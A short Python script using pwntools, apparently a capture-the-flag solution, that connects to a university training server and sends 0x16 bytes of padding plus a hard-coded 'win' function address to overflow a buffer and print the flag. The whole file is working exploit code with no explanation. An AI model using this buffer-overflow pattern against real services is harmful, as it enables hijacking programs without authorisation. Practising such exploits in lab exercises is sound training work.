from pwn import *

LINK = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25154

s = remote(LINK, PORT)

win_function_address = b"\xf1\x86\x04\x08"
s.sendline(b"a"*0x16 + win_function_address)

flag = s.recvuntil(b"}").decode()
print(f"Flag: {flag}")